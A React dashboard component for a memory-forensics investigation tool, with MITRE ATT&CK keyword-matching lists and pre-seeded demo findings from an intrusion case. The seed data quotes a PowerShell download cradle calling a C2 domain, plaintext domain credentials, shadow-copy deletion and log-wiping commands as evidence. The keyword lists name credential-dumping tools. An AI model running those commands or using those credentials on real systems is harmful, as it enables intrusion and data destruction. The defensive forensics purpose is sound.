import { useState, useEffect, useRef, useCallback, useMemo, createRef } from 'react'
import { Card, CardContent, CardHeader, CardTitle } from '@/components/ui/card'
import { Badge } from '@/components/ui/badge'
import { ScrollArea } from '@/components/ui/scroll-area'
import { Wrench, Search, ShieldCheck, XCircle, WifiOff } from 'lucide-react'
import {
  sparkSeries,
  type InvestigationEvent,
  type FindingEvent,
} from '@/lib/chart-data'
import { KpiCard } from '@/components/widgets/kpi-card'
import { ConfidenceDonut } from '@/components/widgets/confidence-donut'
import { ToolUsageChart } from '@/components/widgets/tool-usage-chart'
import { AnimatedList, AnimatedListItem } from '@/components/magicui/animated-list'
import { AnimatedBeam } from '@/components/magicui/animated-beam'
import { motion, useAnimationControls } from 'framer-motion'

const MITRE_TECHNIQUES = [
  // Execution
  { id: 'T1047', name: 'WMI', tactic: 'Execution', keywords: ['wmi', 'wmiprvse'] },
  { id: 'T1059.001', name: 'PowerShell', tactic: 'Execution', keywords: ['powershell', 'encodedcommand'] },
  // Defense Evasion
  { id: 'T1055', name: 'Process Injection', tactic: 'Defense Evasion', keywords: ['rundll32', 'inject', 'malfind', 'hollowing'] },
  { id: 'T1140', name: 'Deobfuscate', tactic: 'Defense Evasion', keywords: ['decode', 'base64', 'encoded', 'xor'] },
  { id: 'T1036', name: 'Masquerading', tactic: 'Defense Evasion', keywords: ['masquerad', 'fake svchost', 'impersonat'] },
  // Credential Access
  { id: 'T1078', name: 'Valid Accounts', tactic: 'Credential Access', keywords: ['password', 'credential', 'logon'] },
  { id: 'T1003', name: 'Credential Dumping', tactic: 'Credential Access', keywords: ['lsass', 'mimikatz', 'hashdump', 'credential dump'] },
  // Discovery
  { id: 'T1087', name: 'Account Discovery', tactic: 'Discovery', keywords: ['get-netuser', 'net user', 'account'] },
  { id: 'T1018', name: 'Remote System Disc.', tactic: 'Discovery', keywords: ['get-netcomputer', 'netscan', 'arp'] },
  // Lateral Movement
  { id: 'T1021', name: 'Remote Services', tactic: 'Lateral Movement', keywords: ['winrm', 'psexec', 'lateral', 'rdp', 'smb'] },
  // C2
  { id: 'T1071.001', name: 'Web Protocols', tactic: 'C2', keywords: ['http', 'c2', 'beacon', 'callback', '8080'] },
  { id: 'T1071.004', name: 'DNS C2', tactic: 'C2', keywords: ['dns tunnel', 'dns c2', 'txt record', 'dns exfil'] },
  { id: 'T1568.002', name: 'DGA', tactic: 'C2', keywords: ['dga', 'domain generation', 'algorith'] },
  { id: 'T1571', name: 'Non-Standard Port', tactic: 'C2', keywords: ['non-standard', 'unusual port', ':4444', ':8443'] },
  // Collection / Exfiltration
  { id: 'T1041', name: 'Exfil Over C2', tactic: 'Exfiltration', keywords: ['exfil', 'data transfer', 'upload'] },
  { id: 'T1485', name: 'Data Destruction', tactic: 'Impact', keywords: ['del ', 'delete', 'destruction', 'wipe'] },
  // Persistence
  { id: 'T1543', name: 'System Services', tactic: 'Persistence', keywords: ['service', 'svcscan', 'svchost', 'daemon'] },
  { id: 'T1547', name: 'Boot/Logon Autostart', tactic: 'Persistence', keywords: ['autorun', 'registry run', 'startup', 'scheduled task'] },
]

const CHAIN_STEPS = [
  { id: 'access', label: 'Initial Access', keywords: ['initial', 'phish', 'exploit', 'dropper', 'download'] },
  { id: 'exec', label: 'Execution', keywords: ['powershell', 'wmi', 'cmd', 'script', 'execute', 'spawn'] },
  { id: 'persist', label: 'Persistence', keywords: ['persist', 'service', 'autorun', 'scheduled', 'registry'] },
  { id: 'c2', label: 'C2', keywords: ['c2', 'beacon', 'callback', 'irc', 'http', 'dns', 'connect'] },
  { id: 'recon', label: 'Discovery', keywords: ['recon', 'discover', 'enumerat', 'scan', 'net user'] },
  { id: 'lateral', label: 'Lateral Mvmt', keywords: ['lateral', 'psexec', 'winrm', 'pivot', 'remote'] },
  { id: 'exfil', label: 'Exfiltration', keywords: ['exfil', 'steal', 'transfer', 'upload', 'relay'] },
]

// SRL-2018 completed investigation — pre-seeded so hosted dashboard shows real results
const T = (offset: number) => new Date(Date.now() - (18 * 60 - offset) * 1000).toISOString()
const SEED_EVENTS: InvestigationEvent[] = [
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=imageinfo image=base-file-memory.img', timestamp: T(0), success: true, return_code: 0, duration_ms: 3200 },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=pslist image=base-file-memory.img', timestamp: T(20), success: true, return_code: 0, duration_ms: 4100 },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=pstree image=base-file-memory.img', timestamp: T(45), success: true, return_code: 0, duration_ms: 3800 },
  { type: 'finding', title: 'Suspicious WmiPrvSE child process', confidence: 'CONFIRMED', observation: 'WmiPrvSE.exe (PID 2924) spawned PowerShell.exe (PID 4072) — atypical parent/child relationship', interpretation: 'WMI used for code execution (T1047)', timestamp: T(60) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=cmdline image=base-file-memory.img', timestamp: T(75), success: true, return_code: 0, duration_ms: 5200 },
  { type: 'finding', title: 'PowerShell encoded command stager', confidence: 'CONFIRMED', observation: 'PS PID 4072 ran 6 EncodedCommand payloads. Decoded: IEX (New-Object Net.WebClient).DownloadString from squirreldirectory.com', interpretation: 'T1059.001 — Base64-encoded download cradle executing Meterpreter stager', timestamp: T(95) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=netscan image=base-file-memory.img', timestamp: T(115), success: true, return_code: 0, duration_ms: 6700 },
  { type: 'finding', title: 'Active C2 connection: 172.16.4.10:8080', confidence: 'CONFIRMED', observation: 'ESTABLISHED TCP connection from base-file.shieldbase.lan to 172.16.4.10:8080 via rundll32.exe', interpretation: 'T1071.001 — Meterpreter C2 over HTTP on non-standard port', timestamp: T(135) },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=squirreldirectory image=base-file-memory.img', timestamp: T(155), success: true, return_code: 0, duration_ms: 44800 },
  { type: 'finding', title: 'C2 domain confirmed: squirreldirectory.com', confidence: 'CONFIRMED', observation: 'HTTP GET /a and Host: squirreldirectory.com found in memory strings. Matches decoded PowerShell payload.', interpretation: 'T1071.001 — Primary C2 domain identified in memory', timestamp: T(210) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=malfind image=base-file-memory.img', timestamp: T(230), success: true, return_code: 0, duration_ms: 12300 },
  { type: 'finding', title: 'Meterpreter injected into rundll32.exe x25', confidence: 'CONFIRMED', observation: '25 rundll32.exe processes with RWX memory regions containing MZ/PE headers — classic Meterpreter reflective injection pattern', interpretation: 'T1055 — Process injection for defense evasion and persistence', timestamp: T(255) },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=spsql image=base-file-memory.img', timestamp: T(270), success: true, return_code: 0, duration_ms: 43200 },
  { type: 'finding', title: 'Plaintext credentials: spsql / sq1@dm1n!', confidence: 'CONFIRMED', observation: '/user:shieldbase\\spsql /password:sq1@dm1n! found in WMI command arguments in memory', interpretation: 'T1078 — Valid account with plaintext password used for lateral movement', timestamp: T(325) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=cmdscan image=base-file-memory.img', timestamp: T(345), success: true, return_code: 0, duration_ms: 5900 },
  { type: 'finding', title: 'WMI lateral movement to 7+ hosts', confidence: 'CONFIRMED', observation: 'wmic /node: commands targeting dc01, mail, sql01, app01, web01, backup, admin hosts with spsql credentials', interpretation: 'T1047 + T1021.006 — WMI + WinRM lateral movement across shieldbase.lan', timestamp: T(375) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=dlllist --pid=4072 image=base-file-memory.img', timestamp: T(395), success: true, return_code: 0, duration_ms: 4400 },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=PowerView image=base-file-memory.img', timestamp: T(415), success: true, return_code: 0, duration_ms: 41100 },
  { type: 'finding', title: 'PowerView recon: Get-NetUser, Invoke-UserHunter', confidence: 'CONFIRMED', observation: 'PowerView cmdlets found in PS PID 4072 memory: Get-NetUser, Get-NetComputer, Invoke-UserHunter', interpretation: 'T1087 + T1018 + T1033 — Domain recon before lateral movement', timestamp: T(465) },
  { type: 'tool_call', tool: 'yara_scan', args: 'rules=case_srl2018.yar image=base-file-memory.img', timestamp: T(480), success: true, return_code: 0, duration_ms: 28400 },
  { type: 'finding', title: 'YARA: 9/9 custom rules matched', confidence: 'CONFIRMED', observation: 'All 9 case-specific YARA rules fired: Meterpreter stager, C2 domain, encoded cmds, spsql creds, PowerView, WMI exec, rundll32 injection, WinRM lateral, data destruction', interpretation: 'Full attack chain corroborated by independent YARA signatures', timestamp: T(520) },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=del /f image=base-file-memory.img', timestamp: T(540), success: true, return_code: 0, duration_ms: 42700 },
  { type: 'finding', title: 'Data destruction commands in memory', confidence: 'INFERRED', observation: 'del /f /s /q commands targeting log directories and VSS deletion (vssadmin delete shadows) found in PS history', interpretation: 'T1485 — Evidence of anti-forensic data destruction stage', timestamp: T(590) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=filescan image=base-file-memory.img', timestamp: T(610), success: true, return_code: 0, duration_ms: 9800 },
  { type: 'tool_call', tool: 'hash_evidence', args: 'image=base-file-memory.img', timestamp: T(640), success: true, return_code: 0, duration_ms: 1200 },
  { type: 'finding', title: 'Investigation complete — 7 confirmed findings', confidence: 'CONFIRMED', observation: 'Full attack chain reconstructed from memory forensics. All findings evidence-backed with tool traceability.', interpretation: 'APT intrusion: Initial access via WMI → PS stager → Meterpreter C2 → Domain recon → Lateral movement → Data destruction', timestamp: T(660) },
]

export function LiveDashboard() {
  const [events, setEvents] = useState<InvestigationEvent[]>(SEED_EVENTS)
  const [connected, setConnected] = useState(false)
  const [startTime, setStartTime] = useState<number | null>(null)
  const [elapsed, setElapsed] = useState('18:42')
  const [activeMitre, setActiveMitre] = useState<Set<string>>(new Set([
    'T1047', 'T1059.001', 'T1055', 'T1140', 'T1078', 'T1087', 'T1018', 'T1021', 'T1071.001', 'T1485'
  ]))
  const [activeChain, setActiveChain] = useState<Set<string>>(new Set([
    'access', 'exec', 'c2', 'recon', 'lateral'
  ]))
  const feedRef = useRef<HTMLDivElement>(null)
  const wsRef = useRef<WebSocket | null>(null)

  // Counts (expensive-ish since we re-filter on every render — memoize so the
  // KPI row doesn't re-walk the events array once per card).
  const counts = useMemo(() => ({
    tools: events.filter(e => e.type === 'tool_call').length,
    findings: events.filter(e => e.type === 'finding').length,
    confirmed: events.filter(e => e.type === 'finding' && e.confidence === 'CONFIRMED').length,
    errors: events.filter(e => e.type === 'tool_call' && !e.success).length,
  }), [events])

  // Sparkline series for each KPI card. 16 buckets is enough to show shape
  // without looking jagged on short runs.
  const sparks = useMemo(() => ({
    tools: sparkSeries(events, e => e.type === 'tool_call'),
    findings: sparkSeries(events, e => e.type === 'finding'),
    confirmed: sparkSeries(events, e => e.type === 'finding' && e.confidence === 'CONFIRMED'),
    errors: sparkSeries(events, e => e.type === 'tool_call' && !e.success),
  }), [events])

  const checkMitre = useCallback((text: string) => {
    const t = text.toLowerCase()
    setActiveMitre(prev => {
      const next = new Set(prev)
      for (const tech of MITRE_TECHNIQUES) {
        if (tech.keywords.some(k => t.includes(k))) next.add(tech.id)
      }
      return next
    })
  }, [])

  const checkChain = useCallback((text: string) => {
    const t = text.toLowerCase()
    setActiveChain(prev => {
      const next = new Set(prev)
      for (const step of CHAIN_STEPS) {
        if (step.keywords.some(k => t.includes(k))) next.add(step.id)
      }
      return next
    })
  }, [])

  const liveStartedRef = useRef(false)

  useEffect(() => {
    function connect() {
      const ws = new WebSocket('ws://localhost:8801')
      wsRef.current = ws
      ws.onopen = () => setConnected(true)
      ws.onclose = () => { setConnected(false); setTimeout(connect, 2000) }
      ws.onerror = () => setTimeout(connect, 3000)
      ws.onmessage = (e) => {
        const event = JSON.parse(e.data) as InvestigationEvent
        if (!liveStartedRef.current) {
          liveStartedRef.current = true
          setEvents([event])
          setActiveMitre(new Set())
          setActiveChain(new Set())
        } else {
          setEvents(prev => [...prev, event])
        }
        setStartTime(prev => prev ?? Date.now())
        const text = event.type === 'tool_call' ? `${event.tool} ${event.args}` : `${event.title} ${event.observation || ''}`
        checkMitre(text)
        checkChain(text)
      }
    }
    connect()
    return () => { wsRef.current?.close() }
  }, [checkMitre, checkChain])

  useEffect(() => {
    if (!startTime) return
    const timer = setInterval(() => {
      const s = Math.floor((Date.now() - startTime) / 1000)
      setElapsed(`${String(Math.floor(s / 60)).padStart(2, '0')}:${String(s % 60).padStart(2, '0')}`)
    }, 1000)
    return () => clearInterval(timer)
  }, [startTime])

  useEffect(() => {
    feedRef.current?.scrollTo({ top: feedRef.current.scrollHeight, behavior: 'smooth' })
  }, [events])

  const kpiCards = [
    { icon: <Wrench className="h-4 w-4" />, value: counts.tools, label: 'Tool Calls', color: 'blue' as const, series: sparks.tools },
    { icon: <Search className="h-4 w-4" />, value: counts.findings, label: 'Findings', color: 'amber' as const, series: sparks.findings },
    { icon: <ShieldCheck className="h-4 w-4" />, value: counts.confirmed, label: 'Confirmed', color: 'emerald' as const, series: sparks.confirmed },
    { icon: <XCircle className="h-4 w-4" />, value: counts.errors, label: 'Errors', color: 'red' as const, series: sparks.errors },
  ]

  return (
    <div className="dashboard-enter flex flex-col gap-4 p-6 min-w-0 min-h-[calc(100vh-56px)]">
      {/* Row 1 — Mission scoreboard */}
      <div className="grid grid-cols-2 lg:grid-cols-4 gap-4 shrink-0">
        {kpiCards.map((card, i) => (
          <div
            key={card.label}
            className="stat-enter"
            style={{ animationDelay: `${400 + i * 100}ms` }}
          >
            <KpiCard {...card} />
          </div>
        ))}
      </div>

      {/* Row 2 — Status bar */}
      <div className="flex items-center justify-between shrink-0">
        <Badge
          variant="outline"
          className={`gap-1.5 text-[10px] font-semibold uppercase tracking-[0.2em] rounded-sm ${
            connected
              ? 'text-[#27ae60] border-[#27ae60]/50 bg-[#27ae60]/10'
              : 'text-[#8a8070] border-[#1e2020] bg-[#141614]'
          }`}
        >
          {connected ? (
            <>
              <span className="relative flex h-2 w-2">
                <span className="absolute inline-flex h-full w-full rounded-full bg-[#27ae60] opacity-75 pulse-live" />
                <span className="relative inline-flex h-2 w-2 rounded-full bg-[#27ae60]" />
              </span>
              Live — Receiving Events
            </>
          ) : (
            <>
              <WifiOff className="h-3 w-3" />
              Demo — SRL-2018 Investigation
            </>
          )}
        </Badge>
        <span className="technical-mono text-sm font-medium tracking-[0.25em] text-[#8a8070]">
          T+ {elapsed}
        </span>
      </div>

      {/* Row 3 — Summary widgets (confidence / tools / attack chain) */}
      <div className="grid grid-cols-1 lg:grid-cols-3 gap-4 shrink-0">
        <ConfidenceDonut events={events} />
        <ToolUsageChart events={events} />
        <AttackChainCard activeChain={activeChain} />
      </div>

      {/* Row 4 — Main activity area (feed + findings) */}
      <div className="grid grid-cols-1 lg:grid-cols-[1fr_360px] gap-4 flex-1 min-h-[420px]">
        <Card className="flex flex-col min-h-0">
          <CardHeader className="flex-row items-center justify-between space-y-0 py-3 px-4 shrink-0">
            <CardTitle className="section-header">
              Investigation Activity
            </CardTitle>
            <Badge variant="secondary" className="text-[10px] font-mono tracking-[0.15em] bg-[#191b19] text-[#8a8070] border-[#1e2020]">
              {counts.tools} events
            </Badge>
          </CardHeader>
          <div className="flex-1 overflow-hidden">
            <ScrollArea className="h-full">
              <div ref={feedRef} className="px-4 pb-4">
                <AnimatedList className="gap-1">
                  {events.map((event, i) => (
                    <AnimatedListItem key={`${event.timestamp}-${i}`}>
                      <FeedItem event={event} />
                    </AnimatedListItem>
                  ))}
                </AnimatedList>
              </div>
            </ScrollArea>
          </div>
        </Card>

        <Card className="flex flex-col min-h-0">
          <CardHeader className="flex-row items-center justify-between space-y-0 py-3 px-4 shrink-0">
            <CardTitle className="section-header">
              Findings
            </CardTitle>
            <Badge variant="secondary" className="text-[10px] font-mono tracking-[0.15em] bg-[#191b19] text-[#8a8070] border-[#1e2020]">
              {counts.findings}
            </Badge>
          </CardHeader>
          <div className="flex-1 overflow-hidden">
            <ScrollArea className="h-full">
              <div className="px-4 pb-4 space-y-2">
                {events
                  .filter(e => e.type === 'finding')
                  .reverse()
                  .map((event, i) => (
                    <FindingCard key={i} event={event as FindingEvent} />
                  ))}
              </div>
            </ScrollArea>
          </div>
        </Card>
      </div>

      {/* Row 5 — MITRE ATT&CK coverage (full width, at the bottom for reference) */}
      <Card className="shrink-0">
        <CardHeader className="py-2.5 px-4">
          <div className="flex items-center justify-between">
            <CardTitle className="section-header">
              MITRE ATT&CK Coverage
            </CardTitle>
            <Badge variant="secondary" className="text-[10px] font-mono tracking-[0.15em] bg-[#191b19] text-[#d4a017] border-[#1e2020]">
              {activeMitre.size} / {MITRE_TECHNIQUES.length}
            </Badge>
          </div>
        </CardHeader>
        <CardContent className="px-4 pb-4">
          <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-4 gap-x-8 gap-y-4">
            {Object.entries(
              MITRE_TECHNIQUES.reduce<Record<string, typeof MITRE_TECHNIQUES>>((acc, tech) => {
                (acc[tech.tactic] ??= []).push(tech)
                return acc
              }, {}),
            ).map(([tactic, techs]) => (
              <div key={tactic}>
                <div className="mission-label mb-2" style={{ fontSize: '8.5px', letterSpacing: '0.28em' }}>
                  {tactic}
                </div>
                <div className="flex flex-wrap gap-1.5">
                  {techs.map(tech => {
                    const active = activeMitre.has(tech.id)
                    return (
                      <PulseOnActivate key={tech.id} active={active}>
                        <span
                          className={`inline-flex items-center gap-1.5 rounded-sm px-2 py-1 technical-mono text-[10px] transition-all duration-500 ${
                            active ? '' : 'opacity-35'
                          }`}
                          style={{
                            background: active ? 'color-mix(in srgb, #c0392b 12%, #141614)' : '#141614',
                            border: active
                              ? '1px solid color-mix(in srgb, #c0392b 50%, transparent)'
                              : '1px solid #1e2020',
                          }}
                        >
                          <span style={{ color: active ? '#d4a017' : '#8a8070' }} className="font-bold">
                            {tech.id}
                          </span>
                          <span style={{ color: active ? '#e8e0d0' : '#8a8070' }}>
                            {tech.name}
                          </span>
                        </span>
                      </PulseOnActivate>
                    )
                  })}
                </div>
              </div>
            ))}
          </div>
        </CardContent>
      </Card>
    </div>
  )
}

function AttackChainCard({ activeChain }: { activeChain: Set<string> }) {
  const containerRef = useRef<HTMLDivElement>(null)
  const stepRefs = useMemo(
    () => CHAIN_STEPS.map(() => createRef<HTMLDivElement>()),
    [],
  )

  return (
    <Card className="flex flex-col">
      <CardHeader className="py-2.5 px-4">
        <CardTitle className="text-[11px] font-semibold uppercase tracking-[0.12em] text-muted-foreground">
          Attack Chain
        </CardTitle>
      </CardHeader>
      <CardContent className="px-4 pb-4 flex-1 flex items-center">
        <div
          ref={containerRef}
          className="relative flex items-start justify-between w-full pb-1"
        >
          {CHAIN_STEPS.map((step, i) => {
            const completed = activeChain.has(step.id)
            const lastCompletedIdx = CHAIN_STEPS.reduce(
              (acc, s, idx) => (activeChain.has(s.id) ? idx : acc),
              -1,
            )
            const isFrontier = i === lastCompletedIdx
            const circleClass = !completed
              ? 'border-[#1e2020] bg-[#141614] text-[#8a8070]/40'
              : isFrontier
              ? 'border-[#d4a017] bg-[#d4a017]/20 text-[#d4a017] pulse-stage-gold-strong'
              : 'border-[#d4a017]/70 bg-[#d4a017]/12 text-[#d4a017] pulse-stage-gold'
            return (
              <div key={step.id} className="flex flex-col items-center gap-2 shrink-0 z-10">
                <div
                  ref={stepRefs[i]}
                  className={`flex h-9 w-9 items-center justify-center rounded-full border-2 technical-mono text-[11px] font-bold transition-colors duration-500 ${circleClass}`}
                >
                  {i + 1}
                </div>
                <span
                  className={`text-[8.5px] font-semibold uppercase tracking-[0.14em] leading-tight text-center max-w-[58px] transition-colors duration-500 ${
                    completed
                      ? isFrontier
                        ? 'text-[#d4a017]'
                        : 'text-[#d4a017]/75'
                      : 'text-[#8a8070]/35'
                  }`}
                >
                  {step.label}
                </span>
              </div>
            )
          })}
          {CHAIN_STEPS.slice(0, -1).map((step, i) => {
            const active = activeChain.has(step.id)
            const nextActive = activeChain.has(CHAIN_STEPS[i + 1].id)
            const flowing = active && nextActive
            return (
              <AnimatedBeam
                key={`beam-${step.id}`}
                containerRef={containerRef}
                fromRef={stepRefs[i]}
                toRef={stepRefs[i + 1]}
                animated={flowing}
                pathColor={flowing ? '#d4a017' : '#1e2020'}
                pathOpacity={flowing ? 0.35 : 0.75}
                pathWidth={flowing ? 2 : 1}
                duration={2}
                delay={i * 0.25}
                gradientStartColor="#d4a017"
                gradientStopColor="#e8e0d0"
              />
            )
          })}
        </div>
      </CardContent>
    </Card>
  )
}

function PulseOnActivate({
  active,
  children,
}: {
  active: boolean
  children: React.ReactNode
}) {
  const controls = useAnimationControls()
  const prev = useRef(active)
  useEffect(() => {
    if (!prev.current && active) {
      controls.start({
        scale: [1, 1.15, 1],
        transition: { duration: 0.3, ease: 'easeOut' },
      })
    }
    prev.current = active
  }, [active, controls])

  return (
    <motion.span animate={controls} className="inline-block">
      {children}
    </motion.span>
  )
}

function FeedItem({ event }: { event: InvestigationEvent }) {
  const ts = new Date(event.timestamp).toLocaleTimeString([], {
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
  })

  if (event.type === 'finding') {
    return (
      <div
        className="relative flex items-start gap-3 rounded-sm py-3 pl-4 pr-3"
        style={{
          background: 'color-mix(in srgb, #d4a017 7%, #141614)',
          borderLeft: '3px solid #d4a017',
        }}
      >
        <span className="technical-mono text-[9.5px] text-[#8a8070]/70 pt-1 shrink-0 tracking-wider">{ts}</span>
        <div className="min-w-0 flex-1">
          <div className="text-[13px] font-semibold text-[#e8e0d0] leading-snug">{event.title}</div>
          <div className="text-[11px] text-[#8a8070] truncate mt-0.5">{event.interpretation}</div>
        </div>
        <span className="finding-stamp">Finding</span>
      </div>
    )
  }

  const isError = !event.success
  const accent = isError ? '#c0392b' : '#d4a017'

  return (
    <div
      className="flex items-start gap-3 rounded-sm px-3 py-2 transition-colors hover:bg-[#191b19]"
    >
      <span className="technical-mono text-[9.5px] text-[#8a8070]/60 pt-1 shrink-0 tracking-wider">{ts}</span>
      <div className="min-w-0 flex-1">
        <div className="flex items-center gap-2">
          <div
            className={`h-1.5 w-1.5 rounded-full shrink-0 ${isError ? 'pulse-live' : ''}`}
            style={{ background: accent }}
          />
          <span
            className="technical-mono text-[12px] font-semibold tracking-wide"
            style={{ color: isError ? '#c0392b' : '#e8e0d0' }}
          >
            {event.tool}
          </span>
        </div>
        <div className="technical-mono text-[11px] text-[#8a8070] truncate mt-0.5">{event.args}</div>
      </div>
      {event.duration_ms > 0 && (
        <span className="technical-mono text-[9.5px] text-[#8a8070]/60 whitespace-nowrap shrink-0 pt-1 tracking-wider">
          {(event.duration_ms / 1000).toFixed(1)}s
        </span>
      )}
    </div>
  )
}

function FindingCard({ event }: { event: FindingEvent }) {
  const toneMap = {
    CONFIRMED: { color: '#27ae60', tilt: 'tilt-right' as const },
    INFERRED: { color: '#d4a017', tilt: '' as const },
    UNCERTAIN: { color: '#c0392b', tilt: 'tilt-right' as const },
  }
  const tone = toneMap[event.confidence]

  return (
    <div
      className="rounded-sm p-3.5 transition-all duration-300 hover:scale-[1.01] animate-in slide-in-from-bottom-2"
      style={{
        background: `color-mix(in srgb, ${tone.color} 7%, #141614)`,
        border: `1px solid color-mix(in srgb, ${tone.color} 22%, #1e2020)`,
      }}
    >
      <span
        className="finding-stamp mb-2"
        style={{
          color: tone.color,
          borderColor: `color-mix(in srgb, ${tone.color} 55%, transparent)`,
          background: `color-mix(in srgb, ${tone.color} 10%, transparent)`,
          transform: tone.tilt === 'tilt-right' ? 'rotate(1.5deg)' : 'rotate(-1.5deg)',
        }}
      >
        {event.confidence}
      </span>
      <div className="text-[13px] font-semibold text-[#e8e0d0] leading-snug mb-1.5 mt-2">
        {event.title}
      </div>
      {event.observation && (
        <div className="text-[11px] text-[#8a8070] leading-relaxed mb-1.5">
          {event.observation}
        </div>
      )}
      {event.interpretation && (
        <div className="technical-mono text-[10.5px] text-[#8a8070]/75 leading-relaxed">
          {event.interpretation}
        </div>
      )}
    </div>
  )
}
